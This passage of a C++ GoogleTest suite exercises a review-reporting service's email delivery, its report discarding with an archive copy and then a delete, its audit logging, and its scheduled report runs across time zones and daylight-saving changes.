    const auto& deliveries = answer.at("deliveries").as_array();
    ASSERT_EQ(deliveries.size(), 2u);
    EXPECT_GT(std::string(deliveries[0].at("created_at").as_string()), std::string(deliveries[1].at("created_at").as_string()));
    EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 2);
}

TEST_F(Reports, AnAddressGmailDoesNotTakeIsFailedAndTheOthersAreStillTried) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    recipients(chelsea_, R"(["a@spa.example", "b@spa.example", "c@spa.example"])");
    sending_on();
    connect_mailbox();
    channel_.failures = {{.kind = notify::SendError::Kind::permanent, .message = "Gmail refused the address"},
                         {.kind = notify::SendError::Kind::transient, .message = "Gmail is limiting the mailbox"}};
    const auto sent = post(std::format("/api/reports/{}/send", id));
    ASSERT_EQ(sent.status, 200u) << sent.body;
    ASSERT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(channel_.sent[0].recipient, "c@spa.example");
    const auto outcome = [&](std::string_view address) {
        return value<std::string>(std::format("SELECT status || ': ' || coalesce(status_reason, '') FROM notification_deliveries "
                                              "WHERE report_id = {} AND recipient = '{}'",
                                              id, address));
    };
    EXPECT_EQ(outcome("a@spa.example"), "failed: Gmail refused the address");
    EXPECT_EQ(outcome("b@spa.example"), "failed: Gmail is limiting the mailbox");
    EXPECT_EQ(outcome("c@spa.example"), "sent: ");
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {} AND status = 'failed' AND sent_at IS NULL", id)), 2);
    // One address reached is a send.
    EXPECT_EQ(json(sent).at("last_sent_at").as_string(),
              value<std::string>(std::format("SELECT {} FROM notification_deliveries WHERE report_id = {} AND status = 'sent'",
                                             db::iso("sent_at"), id)));
    // Nothing is retried.
    run_jobs();
    EXPECT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {} AND attempts = 1", id)), 3);
    EXPECT_EQ(value<std::string>("SELECT after::text FROM audit_log WHERE action = 'report.send'"),
              R"({"sent": 1, "failed": 2, "recipients": 3})");
}

TEST_F(Reports, AChannelThatThrowsLeavesEachAddressFailed) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    recipients(chelsea_, R"(["owner@spa.example", "manager@spa.example"])");
    sending_on();
    connect_mailbox();
    channel_.broken = true;
    const auto sent = post(std::format("/api/reports/{}/send", id));
    ASSERT_EQ(sent.status, 200u) << sent.body;
    const auto answer = json(sent);
    ASSERT_EQ(answer.at("deliveries").as_array().size(), 2u);
    for (const auto& delivery : answer.at("deliveries").as_array()) {
        EXPECT_EQ(delivery.at("status").as_string(), "failed");
        EXPECT_EQ(delivery.at("status_reason").as_string(), "The engine could not hand this message to Gmail; its log says why.");
    }
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {} AND status = 'failed'", id)), 2);
    EXPECT_TRUE(answer.at("last_sent_at").is_null());  // no address reached
}

TEST_F(Reports, TheRecipientsAreTheUnionOfTheLocationsSchedules) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    EXPECT_TRUE(report(id).at("recipients").as_array().empty());
    const auto off = recipients(chelsea_, R"(["owner@spa.example", "manager@spa.example", " Owner@spa.example"])");
    const auto on = schedule(chelsea_, R"("recipients": ["Manager@spa.example", "assistant@spa.example"])");
    recipients(uptown_, R"(["uptown@spa.example"])");
    // Sorted by bytes, each once, from a schedule that is on and one that is off; the other location's are not among them.
    EXPECT_EQ(boost::json::serialize(report(id).at("recipients")), R"(["assistant@spa.example","manager@spa.example","owner@spa.example"])");
    // A schedule's change shows at once.
    ASSERT_EQ(change_schedule(chelsea_, on, R"("recipients": ["deputy@spa.example"])").status, 200u);
    EXPECT_EQ(boost::json::serialize(report(id).at("recipients")), R"(["deputy@spa.example","manager@spa.example","owner@spa.example"])");
    ASSERT_EQ(remove_schedule(chelsea_, on).status, 200u);
    EXPECT_EQ(boost::json::serialize(report(id).at("recipients")), R"(["manager@spa.example","owner@spa.example"])");
    ASSERT_EQ(change_schedule(chelsea_, off, R"("recipients": [])").status, 200u);
    EXPECT_TRUE(report(id).at("recipients").as_array().empty());
    ASSERT_EQ(change_schedule(chelsea_, off, R"("recipients": ["owner@spa.example", "manager@spa.example"])").status, 200u);

    sending_on();
    connect_mailbox();
    ASSERT_EQ(post(std::format("/api/reports/{}/send", id)).status, 200u);
    const auto listed = read(std::format("/api/reports?location_id={}", chelsea_));
    ASSERT_EQ(listed.at("items").as_array().size(), 1u);
    EXPECT_TRUE(listed.at("items").at(0).at("recipients").as_array().empty());
    EXPECT_TRUE(listed.at("items").at(0).at("deliveries").as_array().empty());
    EXPECT_EQ(report(id).at("deliveries").as_array().size(), 2u);
}

TEST_F(Reports, TheDeliveryLogShowsAReportsSends) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    const auto id = generate(chelsea_);
    const auto other = generate(chelsea_);
    recipients(chelsea_, R"(["owner@spa.example", "manager@spa.example"])");
    sending_on();
    connect_mailbox();
    ASSERT_EQ(post(std::format("/api/reports/{}/send", id)).status, 200u);
    ASSERT_EQ(post(std::format("/api/reports/{}/send", other), R"({"recipients": ["owner@spa.example"]})").status, 200u);
    const auto log = read("/api/notification-deliveries?event_type=location_report");
    EXPECT_EQ(log.at("total").as_int64(), 3);
    int of_id = 0;
    int of_other = 0;
    for (const auto& item : log.at("items").as_array()) {
        const auto report_id = item.at("report_id").as_int64();
        of_id += report_id == id ? 1 : 0;
        of_other += report_id == other ? 1 : 0;
        EXPECT_EQ(item.at("requested_by").as_string(), "staff@heyponi.com");
    }
    EXPECT_EQ(of_id, 2);
    EXPECT_EQ(of_other, 1);
}

// ---- discarding (D-104) ---------------------------------------------------------------

namespace {

constexpr std::string_view kNotCopied503 =
    "The report's page could not be copied to the archive (HTTP 503). The report stays \"discarding\"; call again to finish.";
constexpr std::string_view kNotDeleted503 =
    "The report's page could not be deleted after its copy to the archive (HTTP 503). The report stays \"discarding\"; call again to finish.";

}  // namespace


TEST_F(Reports, ADiscardCopiesTheReadyPageToTheArchiveAndThenDeletesIt) {
    const auto id = ready_report();
    const auto page = page_object(id);
    const auto original = public_.objects.at(page);
    public_.operations.clear();
    const auto response = discard(id);
    expect_moved_to_the_archive(id, page, original, response);
    EXPECT_EQ(original.cache_control, "no-store");

    // One entry, in the person's name, written when the discard began; no object's name or address in it.
    EXPECT_EQ(count(std::format("audit_log WHERE action = 'report.discard' AND object_id = '{}' AND actor = 'staff@heyponi.com'", id)), 1);
    EXPECT_EQ(audited_status(id, "before"), "ready");
    EXPECT_EQ(audited_status(id, "after"), "discarding");
    for (const auto& text : {page, archive_object(id), std::string(kPublicBase)}) {
        EXPECT_EQ(count(std::format("audit_log WHERE coalesce(before::text, '') || coalesce(after::text, '') LIKE '%{}%'", text)), 0) << text;
    }
    EXPECT_EQ(report(id).at("status").as_string(), "discarded");
}

TEST_F(Reports, AFailedReportWithAPageIsDiscardedTheSameWay) {
    const auto id = ready_report();
    exec(std::format("UPDATE reports SET status = 'failed', error = 'broken' WHERE id = {}", id));
    const auto page = page_object(id);
    const auto original = public_.objects.at(page);
    public_.operations.clear();
    const auto response = discard(id);
    expect_moved_to_the_archive(id, page, original, response);
    EXPECT_EQ(audited_status(id, "before"), "failed");
    EXPECT_EQ(discard_entries(id), 1);
}

// Named, never stored: the copy and the delete find nothing, and the archive's name is kept.
TEST_F(Reports, AReportWhoseUploadsWereAllRefusedIsDiscardedWithItsArchivesName) {
    add_review(chelsea_, "a1", 5, "2026-10-05T15:00:00Z", "Lovely");
    public_.refuse = true;
    const auto id = generate(chelsea_);
    for (int attempt = 1; attempt < repo::kBuildReportAttempts; ++attempt) {
        clock_.advance(2h);
        run_jobs();
    }
    ASSERT_EQ(status(id), "failed");
    public_.refuse = false;
    const auto page = page_object(id);
    ASSERT_FALSE(page.empty());
    public_.operations.clear();

    const auto response = discard(id);
    ASSERT_EQ(response.status, 200u) << response.body;
    const auto answer = json(response);
    const auto archive = archive_object(id);
    EXPECT_EQ(answer.at("status").as_string(), "discarded");
    EXPECT_EQ(answer.at("archive_url").as_string(), std::string(kPublicBase) + archive);
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive, "remove " + page}));
    EXPECT_TRUE(public_.objects.empty());
}

// The ordinary failed report: nothing was ever named, so nothing is moved.
TEST_F(Reports, AFailedReportWithoutAPageIsDiscardedAtOnce) {
    const auto made = post(std::format("/api/locations/{}/reports", chelsea_), R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})");
    ASSERT_EQ(made.status, 201u) << made.body;
    const auto id = json(made).at("id").as_int64();
    // The stalled-report sweep fails it before its job ran.
    exec("DELETE FROM jobs WHERE kind = 'reports.build'");
    clock_.advance(61min);
    await(reporter_->start_due());
    ASSERT_EQ(status(id), "failed");
    ASSERT_TRUE(page_object(id).empty());

    const auto response = discard(id);
    ASSERT_EQ(response.status, 200u) << response.body;
    const auto answer = json(response);
    EXPECT_EQ(answer.at("status").as_string(), "discarded");
    EXPECT_TRUE(answer.at("url").is_null());
    EXPECT_TRUE(answer.at("archive_url").is_null());
    EXPECT_TRUE(public_.operations.empty());
    EXPECT_EQ(discard_entries(id), 1);
    EXPECT_EQ(audited_status(id, "before"), "failed");
    EXPECT_EQ(audited_status(id, "after"), "discarded");
}

TEST_F(Reports, ABuildingDiscardedOrExpiredReportIsNotDiscarded) {
    const auto discarded = ready_report();
    ASSERT_EQ(discard(discarded).status, 200u);
    const auto expired = generate(chelsea_);
    exec(std::format("UPDATE reports SET status = 'expired' WHERE id = {}", expired));
    const auto building = json(post(std::format("/api/locations/{}/reports", chelsea_),
                                    R"({"period_start": "2026-10-01", "period_end": "2026-10-31"})"))
                              .at("id")
                              .as_int64();
    const auto entries = count("audit_log");
    public_.operations.clear();

    const auto still_building = discard(building);
    EXPECT_EQ(still_building.status, 409u) << still_building.body;
    EXPECT_EQ(error_code(still_building), "report_not_ready");
    EXPECT_EQ(error_message(still_building), "A report that is still being built cannot be discarded.");
    for (const auto id : {discarded, expired}) {
        const auto again = discard(id);
        EXPECT_EQ(again.status, 409u) << id;
        EXPECT_EQ(error_code(again), "report_discarded") << id;
        EXPECT_EQ(error_message(again), "The report is discarded already.");
    }
    const auto unknown = discard(999999);
    EXPECT_EQ(unknown.status, 404u);
    EXPECT_EQ(error_code(unknown), "not_found");
    EXPECT_EQ(status(building), "building");
    EXPECT_EQ(status(expired), "expired");
    EXPECT_TRUE(public_.operations.empty());
    EXPECT_EQ(count("audit_log"), entries);
}

TEST_F(Reports, WithoutABucketAReportWithAPageIsNotDiscarded) {
    const auto id = ready_report();
    // The same report, read by an engine that has no bucket any more.
    start(false);
    public_.operations.clear();
    const auto refused = discard(id);
    EXPECT_EQ(refused.status, 409u) << refused.body;
    EXPECT_EQ(error_code(refused), "no_public_bucket");
    EXPECT_EQ(status(id), "ready");
    EXPECT_TRUE(archive_object(id).empty());
    EXPECT_TRUE(public_.operations.empty());
    EXPECT_EQ(discard_entries(id), 0);
}

// A discard that broke off, called again by an engine that has no bucket any more: refused, and the report keeps its
// state and its archive's name for an engine that has one.
TEST_F(Reports, WithoutABucketADiscardingReportIsNotFinished) {
    const auto id = ready_report();
    const auto page = page_object(id);
    public_.refuse_copy = true;
    ASSERT_EQ(discard(id).status, 502u);
    const auto archive = archive_object(id);
    ASSERT_FALSE(archive.empty());
    start(false);
    public_.refuse_copy = false;
    public_.operations.clear();
    const auto refused = discard(id);
    EXPECT_EQ(refused.status, 409u) << refused.body;
    EXPECT_EQ(error_code(refused), "no_public_bucket");
    EXPECT_EQ(status(id), "discarding");
    EXPECT_EQ(archive_object(id), archive);
    EXPECT_TRUE(public_.objects.contains(page));
    EXPECT_TRUE(public_.operations.empty());
    EXPECT_EQ(discard_entries(id), 1);
}

TEST_F(Reports, ACopyThatFailsDeletesNothingAndASecondCallFinishes) {
    const auto id = ready_report();
    const auto page = page_object(id);
    public_.refuse_copy = true;
    public_.operations.clear();
    const auto failed = discard(id);
    EXPECT_EQ(failed.status, 502u) << failed.body;
    EXPECT_EQ(error_code(failed), "storage_failed");
    EXPECT_EQ(error_message(failed), kNotCopied503);
    const auto archive = archive_object(id);
    ASSERT_FALSE(archive.empty());
    for (const auto& text : {page, archive, std::string("scripted outage")}) EXPECT_THAT(failed.body, Not(HasSubstr(text)));
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive})) << "no delete after a failed copy";
    EXPECT_TRUE(public_.objects.contains(page));
    const auto discarding = report(id);
    EXPECT_EQ(discarding.at("status").as_string(), "discarding");
    EXPECT_TRUE(discarding.at("url").is_null());
    EXPECT_TRUE(discarding.at("archive_url").is_null());
    EXPECT_EQ(discard_entries(id), 1);

    public_.refuse_copy = false;
    public_.operations.clear();
    const auto finished = discard(id);
    ASSERT_EQ(finished.status, 200u) << finished.body;
    EXPECT_EQ(json(finished).at("status").as_string(), "discarded");
    EXPECT_EQ(archive_object(id), archive) << "the archive's name is never replaced";
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive, "remove " + page}));
    EXPECT_TRUE(public_.objects.contains(archive));
    EXPECT_FALSE(public_.objects.contains(page));
    EXPECT_EQ(discard_entries(id), 1);
}

// No token for Cloud Storage keeps its endpoint's status (a 404 here), which is no answer about the page: the message says so.
TEST_F(Reports, ACopyWithoutATokenSaysSo) {
    const auto id = ready_report();
    public_.copy_error = storage::ApiError{storage::ApiError::Kind::not_configured, 404, "token endpoint: not found"};
    const auto failed = discard(id);
    EXPECT_EQ(failed.status, 502u) << failed.body;
    EXPECT_EQ(error_message(failed), "The report's page could not be copied to the archive (the engine has no access token for Cloud "
                                     "Storage). The report stays \"discarding\"; call again to finish.");
    EXPECT_THAT(failed.body, Not(HasSubstr("token endpoint")));
    EXPECT_EQ(status(id), "discarding");
}

TEST_F(Reports, ACopyThatThrowsIsA502AndDeletesNothing) {
    const auto id = ready_report();
    const auto page = page_object(id);
    public_.unreachable = true;
    public_.operations.clear();
    const auto failed = discard(id);
    EXPECT_EQ(failed.status, 502u) << failed.body;
    EXPECT_EQ(error_code(failed), "storage_failed");
    EXPECT_EQ(error_message(failed), "The report's page could not be copied to the archive (the connection to Cloud Storage failed). The report "
                                     "stays \"discarding\"; call again to finish.");
    EXPECT_THAT(failed.body, Not(HasSubstr("connection reset")));
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive_object(id)}));
    EXPECT_TRUE(public_.objects.contains(page));
    EXPECT_EQ(status(id), "discarding");
}

TEST_F(Reports, ADeleteThatFailsLeavesTheArchiveAndASecondCallFinishes) {
    const auto id = ready_report();
    const auto page = page_object(id);
    public_.refuse_remove = true;
    const auto failed = discard(id);
    EXPECT_EQ(failed.status, 502u) << failed.body;
    EXPECT_EQ(error_message(failed), kNotDeleted503);
    const auto archive = archive_object(id);
    EXPECT_EQ(status(id), "discarding");
    EXPECT_TRUE(public_.objects.contains(archive));
    EXPECT_TRUE(public_.objects.contains(page));

    public_.refuse_remove = false;
    public_.operations.clear();
    const auto finished = discard(id);
    ASSERT_EQ(finished.status, 200u) << finished.body;
    EXPECT_EQ(json(finished).at("status").as_string(), "discarded");
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive, "remove " + page}));
    EXPECT_TRUE(public_.objects.contains(archive));
    EXPECT_FALSE(public_.objects.contains(page));
    EXPECT_EQ(discard_entries(id), 1);
}

TEST_F(Reports, ADeleteThatThrowsIsA502AndLeavesTheArchive) {
    const auto id = ready_report();
    const auto page = page_object(id);
    public_.remove_throws = true;
    const auto failed = discard(id);
    EXPECT_EQ(failed.status, 502u) << failed.body;
    EXPECT_EQ(error_code(failed), "storage_failed");
    EXPECT_EQ(error_message(failed), "The report's page could not be deleted after its copy to the archive (the connection to Cloud Storage "
                                     "failed). The report stays \"discarding\"; call again to finish.");
    EXPECT_EQ(status(id), "discarding");
    EXPECT_TRUE(public_.objects.contains(archive_object(id)));
    EXPECT_TRUE(public_.objects.contains(page));
}

// The engine stopped after the delete, before the last step.
TEST_F(Reports, ADiscardThatBrokeOffAfterItsDeleteIsFinished) {
    const auto id = ready_report();
    const auto page = page_object(id);
    const auto archive = "a/" + std::string(43, 'A') + ".html";
    auto moved = public_.objects.at(page);
    moved.name = archive;
    public_.objects.erase(page);
    public_.objects.insert_or_assign(archive, std::move(moved));
    exec(std::format("UPDATE reports SET status = 'discarding', archive_object = '{}' WHERE id = {}", archive, id));
    public_.operations.clear();

    const auto finished = discard(id);
    ASSERT_EQ(finished.status, 200u) << finished.body;
    const auto answer = json(finished);
    EXPECT_EQ(answer.at("status").as_string(), "discarded");
    EXPECT_EQ(answer.at("archive_url").as_string(), std::string(kPublicBase) + archive);
    EXPECT_EQ(public_.operations, (std::vector<std::string>{"copy " + page + " " + archive, "remove " + page}));
    EXPECT_TRUE(public_.objects.contains(archive)) << "a copy that finds no original leaves the archive as it is";
}

TEST_F(Reports, AnotherPersonFinishesADiscardAndTheEntryStaysTheFirstPersons) {
    const auto id = ready_report();
    public_.refuse_copy = true;
    ASSERT_EQ(discard(id).status, 502u);
    public_.refuse_copy = false;
    const auto other = sign_in(staff("colleague@heyponi.com"));
    const auto finished = call(verb::post, std::format("/api/reports/{}/discard", id), other, "{}");
    ASSERT_EQ(finished.status, 200u) << finished.body;
    EXPECT_EQ(json(finished).at("status").as_string(), "discarded");
    EXPECT_EQ(discard_entries(id), 1);
    EXPECT_EQ(count(std::format("audit_log WHERE action = 'report.discard' AND object_id = '{}' AND actor = 'staff@heyponi.com'", id)), 1);
}

TEST_F(Reports, ADiscardedReportIsNotSentAndKeepsItsDeliveries) {
    const auto id = ready_report();
    recipients(chelsea_, R"(["owner@spa.example"])");
    sending_on();
    connect_mailbox();
    ASSERT_EQ(post(std::format("/api/reports/{}/send", id)).status, 200u);
    ASSERT_EQ(discard(id).status, 200u);

    const auto refused = post(std::format("/api/reports/{}/send", id));
    EXPECT_EQ(refused.status, 409u);
    EXPECT_EQ(error_code(refused), "report_not_ready");
    EXPECT_EQ(channel_.sent.size(), 1u);
    const auto listed = read("/api/reports?status=discarded");
    ASSERT_EQ(listed.at("total").as_int64(), 1);
    EXPECT_EQ(listed.at("items").at(0).at("id").as_int64(), id);
    const auto deliveries = report(id).at("deliveries").as_array();
    ASSERT_EQ(deliveries.size(), 1u);
    EXPECT_EQ(deliveries.at(0).at("recipient").as_string(), "owner@spa.example");
}

// ---- schedules --------------------------------------------------------------------------

TEST_F(Reports, AScheduleBuildsOneReportPerRunInItsLocationsTimeZone) {
    // The clock: 2026-11-10 12:00 UTC, which is 07:00 in New York. A daily schedule at 09:00.
    const auto id = schedule(chelsea_, R"("frequency": "daily", "time": "09:00")");
    EXPECT_EQ(await(reporter_->start_due()), 0);  // 09:00 has not come
    clock_.advance(2h);
    EXPECT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(await(reporter_->start_due()), 0);  // once per run, however often the job looks
    run_jobs();

    const auto listed = read(std::format("/api/reports?location_id={}", chelsea_));
    ASSERT_EQ(listed.at("total").as_int64(), 1);
    const auto& made = listed.at("items").at(0);
    EXPECT_EQ(made.at("period_start").as_string(), "2026-11-09");
    EXPECT_EQ(made.at("period_end").as_string(), "2026-11-09");
    EXPECT_EQ(made.at("time_zone").as_string(), "America/New_York");
    EXPECT_EQ(made.at("schedule_id").as_int64(), id);
    EXPECT_TRUE(made.at("requested_by").is_null());
    EXPECT_EQ(made.at("status").as_string(), "ready");
    EXPECT_EQ(listed_schedule(chelsea_, id).at("last_run_on").as_string(), "2026-11-10");
    EXPECT_EQ(count("audit_log WHERE action = 'report.create' AND actor = 'system:report-schedule'"), 1);

    // The next day, once.
    clock_.advance(24h);
    EXPECT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    // After a long stop only the latest run is made up for.
    clock_.advance(24h * 5);
    EXPECT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(count("reports"), 3);
    EXPECT_EQ(value<std::string>("SELECT period_start::text FROM reports ORDER BY id DESC LIMIT 1"), "2026-11-15");
}

TEST_F(Reports, AScheduleMadeOrChangedAfterItsTimeDoesNotRunForIt) {
    clock_.advance(3h);  // 10:00 in New York
    const auto id = schedule(chelsea_, R"("frequency": "daily", "time": "09:00")");
    EXPECT_EQ(await(reporter_->start_due()), 0);
    // Moved to 08:00 at 10:30: no run today for a time that has passed.
    clock_.advance(30min);
    ASSERT_EQ(change_schedule(chelsea_, id, R"("time": "08:00")").status, 200u);
    EXPECT_EQ(await(reporter_->start_due()), 0);
    clock_.advance(24h);
    EXPECT_EQ(await(reporter_->start_due()), 1);
}

TEST_F(Reports, WeeklyAndMonthlySchedulesCoverTheWeekAndTheMonthBefore) {
    schedule(chelsea_, R"("frequency": "weekly", "weekday": 3, "time": "08:00")");
    schedule(buffet_, R"("frequency": "monthly", "month_day": 5, "time": "09:00")");
    // Wednesday November 11 at 08:00 in New York, then December 5.
    clock_.set(test::t0() + 25h);
    EXPECT_EQ(await(reporter_->start_due()), 1);
    EXPECT_EQ(value<std::string>("SELECT period_start::text || '..' || period_end::text FROM reports ORDER BY id DESC LIMIT 1"),
              "2026-11-04..2026-11-10");
    clock_.set(core::TimePoint(std::chrono::sys_days{std::chrono::year{2026} / 12 / 5} + 14h));
    EXPECT_EQ(await(reporter_->start_due()), 2);  // the monthly one, and the weekly one's latest run
    EXPECT_EQ(value<std::string>(std::format(
                  "SELECT period_start::text || '..' || period_end::text FROM reports WHERE location_id = {} ORDER BY id DESC LIMIT 1",
                  buffet_)),
              "2026-11-01..2026-11-30");
}

TEST_F(Reports, ADailyScheduleRunsOnceOnTheDaysClocksChange) {
    // 01:30 in New York exists twice on 2026-11-01 and 02:30 does not exist on 2027-03-14.
    schedule(chelsea_, R"("frequency": "daily", "time": "01:30")");
    schedule(buffet_, R"("frequency": "daily", "time": "02:30")");
    exec("UPDATE report_schedules SET created_at = '2026-10-01T00:00:00Z', updated_at = '2026-10-01T00:00:00Z'");
    const auto at = [](int y, unsigned m, unsigned d, std::chrono::minutes time) {
        return core::TimePoint(std::chrono::sys_days{std::chrono::year{y} / m / d} + time);
    };
    const auto runs = [&](std::int64_t location) { return count(std::format("reports WHERE location_id = {}", location)); };

    clock_.set(at(2026, 11, 1, 5h + 29min));
    await(reporter_->start_due());  // the runs of October 31, to start from a known state
    const auto spa_before = runs(chelsea_);
    clock_.set(at(2026, 11, 1, 5h + 30min));  // the first 01:30 (EDT)
    await(reporter_->start_due());
    EXPECT_EQ(runs(chelsea_), spa_before + 1);
    clock_.set(at(2026, 11, 1, 6h + 30min));  // the second 01:30 (EST): no second report
    await(reporter_->start_due());
    EXPECT_EQ(runs(chelsea_), spa_before + 1);

    clock_.set(at(2027, 3, 14, 6h + 59min));
    await(reporter_->start_due());
    const auto buffet_before = runs(buffet_);
    clock_.set(at(2027, 3, 14, 7h));  // 03:00 EDT, the first moment after the gap
    await(reporter_->start_due());
    EXPECT_EQ(runs(buffet_), buffet_before + 1);
    EXPECT_EQ(value<std::string>(std::format("SELECT period_start::text FROM reports WHERE location_id = {} ORDER BY id DESC LIMIT 1",
                                             buffet_)),
              "2027-03-13");
}

TEST_F(Reports, AScheduleSendsByItselfOnceAndOnlyWhereAPersonSaidSo) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    recipients(uptown_, R"(["uptown@spa.example"])");
    sending_on();
    connect_mailbox();
    const auto by_itself = schedule(chelsea_, R"("frequency": "daily", "time": "09:00", "auto_send": true,
                                                 "recipients": ["owner@spa.example", "manager@spa.example", "Owner@spa.example"])");
    EXPECT_TRUE(listed_schedule(chelsea_, by_itself).at("auto_send").as_bool());
    const auto waits = schedule(uptown_, R"("frequency": "daily", "time": "09:00")");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 2);
    run_jobs();
    const auto by_hand = generate(chelsea_);

    const auto sent = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", by_itself));
    EXPECT_EQ(report(sent).at("auto_send_status").as_string(), "done");
    EXPECT_EQ(value<std::string>(std::format("SELECT auto_send_status FROM reports WHERE schedule_id = {}", waits)), "off");
    EXPECT_EQ(report(by_hand).at("auto_send_status").as_string(), "off");
    EXPECT_TRUE(report(sent).at("last_sent_at").is_string());  // the schedule's send counts
    EXPECT_TRUE(report(by_hand).at("last_sent_at").is_null());
    EXPECT_EQ(count("reports WHERE status = 'ready'"), 3);

    // Its schedule's recipients, each once, in the schedule's name.
    ASSERT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");
    EXPECT_EQ(channel_.sent[1].recipient, "owner@spa.example");
    EXPECT_THAT(channel_.sent[0].body, HasSubstr(std::string(report(sent).at("url").as_string())));
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {} AND status = 'sent' AND requested_by IS NULL", sent)), 2);
    EXPECT_EQ(count("notification_deliveries"), 2);
    const auto served = report(sent);
    for (const auto& delivery : served.at("deliveries").as_array()) EXPECT_TRUE(delivery.at("requested_by").is_null());
    EXPECT_EQ(count("audit_log WHERE action = 'report.send' AND actor = 'system:report-schedule'"), 1);

    // A second run of its build sends nothing more.
    await(reporter_->build(sent, false));
    run_jobs();
    EXPECT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(count("notification_deliveries"), 2);
}

TEST_F(Reports, AReportItsScheduleCouldNotSendWaitsForAPerson) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    recipients(chelsea_, R"(["owner@spa.example"])");
    connect_mailbox();
    schedule(chelsea_, R"("frequency": "daily", "time": "09:00", "auto_send": true)");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();  // sending is off when it is built
    const auto id = value<std::int64_t>("SELECT id FROM reports");
    EXPECT_EQ(status(id), "ready");
    EXPECT_EQ(report(id).at("auto_send_status").as_string(), "pending");
    EXPECT_TRUE(report(id).at("last_sent_at").is_null());
    EXPECT_TRUE(channel_.sent.empty());
    EXPECT_EQ(count("notification_deliveries"), 0);
    EXPECT_EQ(count("audit_log WHERE action = 'report.send'"), 0);

    // Nothing looks at it again: switching sending on sends nothing by itself, a person does.
    sending_on();
    clock_.advance(10min);
    await(reporter_->start_due());
    run_jobs();
    EXPECT_TRUE(channel_.sent.empty());
    const auto sent = post(std::format("/api/reports/{}/send", id));
    ASSERT_EQ(sent.status, 200u) << sent.body;
    EXPECT_EQ(channel_.sent.size(), 1u);
    EXPECT_EQ(json(sent).at("auto_send_status").as_string(), "pending");  // what its schedule did
    const auto first = std::string(json(sent).at("last_sent_at").as_string());
    EXPECT_EQ(status(id), "ready");
    // A later send moves it, in the list as in the report.
    clock_.advance(1h);
    ASSERT_EQ(post(std::format("/api/reports/{}/send", id)).status, 200u);
    const auto again = std::string(report(id).at("last_sent_at").as_string());
    EXPECT_GT(again, first);
    EXPECT_EQ(json(get("/api/reports", browser_)).at("items").at(0).at("last_sent_at").as_string(), again);
}

TEST_F(Reports, AScheduledReportGoesToItsOwnSchedulesRecipients) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    sending_on();
    connect_mailbox();
    const auto by_itself = schedule(chelsea_, R"("auto_send": true, "recipients": ["owner@spa.example", "manager@spa.example"])");
    const auto other = schedule(chelsea_, R"("auto_send": true, "time": "10:00", "recipients": ["assistant@spa.example"])");
    recipients(chelsea_, R"(["deputy@spa.example"])");
    clock_.advance(2h);  // 09:00 has passed in New York, 10:00 has not
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();

    const auto sent = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", by_itself));
    EXPECT_EQ(report(sent).at("auto_send_status").as_string(), "done");
    ASSERT_EQ(channel_.sent.size(), 2u);
    EXPECT_EQ(channel_.sent[0].recipient, "manager@spa.example");
    EXPECT_EQ(channel_.sent[1].recipient, "owner@spa.example");
    // The location's other schedules' addresses get nothing of it, although a person's send could reach them.
    EXPECT_EQ(count("notification_deliveries WHERE recipient IN ('assistant@spa.example', 'deputy@spa.example')"), 0);
    EXPECT_EQ(report(sent).at("recipients").as_array().size(), 4u);

    // The other schedule's report goes to its own recipient only.
    clock_.advance(1h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    run_jobs();
    ASSERT_EQ(channel_.sent.size(), 3u);
    EXPECT_EQ(channel_.sent[2].recipient, "assistant@spa.example");
    const auto second = value<std::int64_t>(std::format("SELECT id FROM reports WHERE schedule_id = {}", other));
    EXPECT_EQ(count(std::format("notification_deliveries WHERE report_id = {}", second)), 1);
    EXPECT_EQ(count("notification_deliveries WHERE requested_by IS NOT NULL"), 0);
}

TEST_F(Reports, AScheduledReportWhoseScheduleWasDeletedWaitsForAPerson) {
    add_review(chelsea_, "a1", 5, "2026-11-09T15:00:00Z", "Lovely");
    sending_on();
    connect_mailbox();
    const auto gone = schedule(chelsea_, R"("auto_send": true, "recipients": ["owner@spa.example"])");
    recipients(chelsea_, R"(["manager@spa.example"])");
    clock_.advance(2h);
    ASSERT_EQ(await(reporter_->start_due()), 1);
    const auto id = value<std::int64_t>("SELECT id FROM reports");
    EXPECT_EQ(status(id), "building");
    ASSERT_EQ(remove_schedule(chelsea_, gone).status, 200u);
    run_jobs();

    // Built, and not sent: its schedule's recipients went with it, and the location's others are not its schedule's.
    EXPECT_EQ(status(id), "ready");
    EXPECT_TRUE(report(id).at("schedule_id").is_null());
